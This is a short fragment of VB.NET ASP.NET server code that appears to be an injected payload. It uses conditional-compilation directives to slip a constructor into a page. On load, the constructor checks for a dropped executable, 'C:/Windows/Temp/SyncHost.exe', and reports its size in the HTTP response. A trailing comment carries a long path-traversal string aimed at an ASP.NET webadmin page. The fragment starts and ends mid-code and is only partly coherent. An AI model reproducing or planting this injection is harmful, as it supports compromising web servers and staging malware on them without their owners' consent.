:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:/Windows/"&"Temp/SyncHost.exe"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub
Sub R(__ctrl)
#Const P=1'/
#EndIf
'f637b942/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
